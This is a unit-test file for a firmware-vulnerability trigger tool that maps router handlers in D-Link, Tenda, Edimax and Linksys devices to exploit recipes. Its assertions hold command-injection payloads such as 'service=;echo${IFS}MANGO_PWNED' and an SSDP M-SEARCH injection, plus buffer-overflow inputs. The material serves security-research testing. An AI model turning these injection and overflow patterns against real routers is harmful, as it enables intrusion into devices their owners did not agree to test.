"""Tests for learned data-driven dynamic trigger recipes."""
import unittest

from mango.dynamic import trigger_recipes


class TestDynamicTriggerRecipes(unittest.TestCase):
    def test_unified_recipes_are_valid_and_cover_learned_handlers(self):
        recipes = trigger_recipes.load_recipes()
        self.assertEqual(trigger_recipes.validate_recipes(recipes), [])
        self.assertEqual(len(recipes), 34)
        self.assertTrue(all(r.get("request", {}).get("executable") for r in recipes))
        for handler in ("soapcgi_main", "genacgi_main", "scandir_main", "ssdpcgi_main",
                        "formGetSysToolDDNS", "sub_41B470", "setup.stopBlinkingNodeLed",
                        "formExpandDlnaFile", "formWifiWpsOOB", "fromAdvSetLanip",
                        "GetParentControlInfo", "setSmartPowerManagement",
                        "formAccept", "stainfo", "sub_411B48", "sub_411EC4",
                        "authenticationcgi_main", "sub_4B530", "sub_8A020",
                        "sub_9AF70"):
            self.assertTrue(trigger_recipes.recipes_for_handler(recipes, handler))
        ids = {r["id"] for r in recipes}
        self.assertIn("dir816l-206-soap-service-cmd", ids)
        self.assertIn("dir816l-206-gena-callback-cmd", ids)
        self.assertIn("dir816l-206-ssdp-httpst-cmd", ids)
        self.assertIn("tenda-ac18-formgetsystoolddns-pre-request", ids)
        self.assertIn("dlink-r32-action-fpath-self", ids)
        self.assertIn("linksys-ln1400-lua-delaytimer", ids)
        self.assertIn("tenda-ac18-formexpanddlnafile-sprintf", ids)
        self.assertIn("edimax-6478-formaccept-submiturl-ci", ids)
        self.assertIn("dir615c2-303-wps-pin-command-injection", ids)
        self.assertIn("dir615c2-303-ntp-server-command-injection", ids)
        self.assertIn("dir816l-206-authenticationcgi-password-crash", ids)
        self.assertIn("m60-112-getclientinfo-topology", ids)
        self.assertIn("m60-112-getmeshsettings-topology", ids)
        self.assertIn("m60-112-getuplink-resolv-crash", ids)

    def test_executable_selection_matches_source_chain_and_wildcard(self):
        recipes = trigger_recipes.load_recipes()
        ddns = trigger_recipes.select_recipe_for_queue(
            recipes, {"function": "formGetSysToolDDNS", "source_param": "adv.ddns1.user",
                      "chain_index": 2})
        self.assertEqual(ddns["id"], "tenda-ac18-formgetsystoolddns-pre-request")
        self.assertTrue(ddns["request"]["executable"])
        oob_bad_chain = trigger_recipes.select_recipe_for_queue(
            recipes, {"function": "formWifiWpsOOB", "source_param": "index",
                      "chain_index": 2})
        self.assertIsNone(oob_bad_chain)
        oob = trigger_recipes.select_recipe_for_queue(
            recipes, {"function": "formWifiWpsOOB", "source_param": "index",
                      "chain_index": 3})
        self.assertEqual(oob["id"], "tenda-ac18-formwifiwpsoob-index-sprintf")
        wps = trigger_recipes.select_recipe_for_queue(
            recipes, {"function": "formWifiWpsStart", "source_param": "index",
                      "chain_index": 0})
        self.assertEqual(wps["id"], "tenda-ac18-wps-duplicate-route-hook")
        self.assertIn("hooks/tenda-ac18-wps-start-route.json",
                      wps["request"]["requires_hooks"])
        # Hint-only recipes (no executable request) must not be auto-executed.
        hint_only = trigger_recipes.select_recipe_for_queue(
            [{"id": "hint", "cves": [],
              "match": {"handler": "hint_handler", "source_param": "x"},
              "request": {"method": "POST", "target": "/x"},
              "evidence": {"type": "dynamic_crash"}}],
            {"function": "hint_handler", "source_param": "x",
             "chain_index": 0})
        self.assertIsNone(hint_only)

    def test_soap_gena_chain_mapping_and_raw_http_expansion(self):
        recipes = trigger_recipes.load_recipes()
        cases = [
            ({"function": "soapcgi_main", "source_param": "REQUEST_URI",
              "chain_index": 4, "sink": "system"}, "dir816l-206-soap-service-cmd"),
            ({"function": "soapcgi_main", "source_param": "REQUEST_URI",
              "chain_index": 0, "sink": "sprintf"}, "dir816l-206-soapaction-overflow"),
            ({"function": "genacgi_main", "source_param": "REQUEST_URI",
              "chain_index": 1, "sink": "sprintf"}, "dir816l-206-gena-service-overflow"),
            ({"function": "genacgi_main", "source_param": "REQUEST_URI",
              "chain_index": 0, "sink": "sprintf"}, "dir816l-206-gena-callback-cmd"),
        ]
        selected = []
        for item, rid in cases:
            recipe = trigger_recipes.select_recipe_for_queue(recipes, item)
            self.assertEqual(recipe["id"], rid)
            selected.append(recipe)
        service_req = trigger_recipes.raw_http_requests(
            selected[0], cases[0][0], host="192.168.0.1", port=80)[0]
        self.assertEqual(service_req["method"], "POST")
        self.assertIn("service=;echo${IFS}MANGO_PWNED", service_req["path"])
        self.assertEqual(service_req["port"], 49152)
        self.assertIn("Envelope", service_req["body"])
        gena_req = trigger_recipes.raw_http_requests(
            selected[2], cases[2][0], host="192.168.0.1", port=80)[0]
        self.assertEqual(gena_req["method"], "UNSUBSCRIBE")
        self.assertIn("A" * 600, gena_req["path"])
        self.assertEqual(gena_req["headers"]["SID"], "abc")

    def test_raw_http_expands_multipart_boundary_and_recomputes_length(self):
        recipes = trigger_recipes.load_recipes()
        item = {"function": "_read_multipart_form_data", "source_param": "CONTENT_TYPE",
                "chain_index": 0, "sink": "strcpy"}
        recipe = trigger_recipes.select_recipe_for_queue(recipes, item)
        self.assertEqual(recipe["id"],
                         "dlink-dir816l-253-indexcgi-contenttype-boundary")
        req = trigger_recipes.raw_http_requests(recipe, item, host="192.168.0.1", port=80)[0]
        self.assertEqual(req["path"], "/index.cgi")
        self.assertEqual(len(req["headers"]["Content-Type"]),
                         len("multipart/form-data; boundary=") + 2500)
        self.assertEqual(req["headers"]["Content-Length"], "0")

    def test_ssdp_recipe_generates_raw_udp_msearch(self):
        recipes = trigger_recipes.load_recipes()
        item = {"function": "ssdpcgi_main", "source_param": "REMOTE_ADDR",
                "chain_index": 0, "sink": "system"}
        recipe = trigger_recipes.select_recipe_for_queue(recipes, item)
        self.assertEqual(recipe["id"], "dir816l-206-ssdp-httpst-cmd")
        request = trigger_recipes.raw_udp_requests(recipe, item)[0]
        self.assertEqual(request["protocol"], "udp")
        self.assertEqual(request["host"], "239.255.255.250")
        self.assertEqual(request["port"], 1900)
        self.assertTrue(request["udp_payload"].startswith("M-SEARCH * HTTP/1.1\r\n"))
        self.assertIn("ST: uuid:;echo${IFS}SSDP_PWNED>", request["udp_payload"])

    def test_lua_recipe_renders_safe_lua_literal_and_header(self):
        recipes = trigger_recipes.load_recipes()
        item = {"function": "setup.stopBlinkingNodeLed",
                "source_param": "delayTimer"}
        recipe = trigger_recipes.select_recipe_for_queue(recipes, item)
        self.assertEqual(recipe["id"], "linksys-ln1400-lua-delaytimer")
        from mango.dynamic import lua_runner
        script = lua_runner.render_script(recipe, "0; touch /tmp/x")
        self.assertIn("local setup = require('setup')", script)
        self.assertIn('delayTimer="0; touch /tmp/x"', script)
        self.assertIn("pcall", script)

    def test_m60_dhmapi_recipe_builds_protected_action_request(self):
        recipes = trigger_recipes.load_recipes()
        item = {"function": "sub_4B530", "source_param": "AL MAC",
                "chain_index": 0, "sink": "strcpy"}
        recipe = trigger_recipes.select_recipe_for_queue(recipes, item)
        self.assertEqual(recipe["id"], "m60-112-getclientinfo-topology")
        req = trigger_recipes.raw_dhmapi_requests(
            recipe, item, host="192.168.0.1", port=80)[0]
        self.assertEqual(req["protocol"], "dhmapi")
        self.assertEqual(req["dhmapi_action"], "GetClientInfo")
        self.assertIn("<GetClientInfo></GetClientInfo>", req["dhmapi_body"])
        self.assertEqual(req["path"], "/DHMAPI/")

    def test_missing_handler_or_evidence_is_rejected(self):
        issues = trigger_recipes.validate_recipes([
            {"id": "x", "cves": ["CVE-X"], "match": {},
             "request": {"method": "GET", "target": "/x"}, "evidence": {}}
        ])
        self.assertTrue(any("match.handler" in issue for issue in issues))
        self.assertTrue(any("evidence.type" in issue for issue in issues))


if __name__ == "__main__":
    unittest.main()
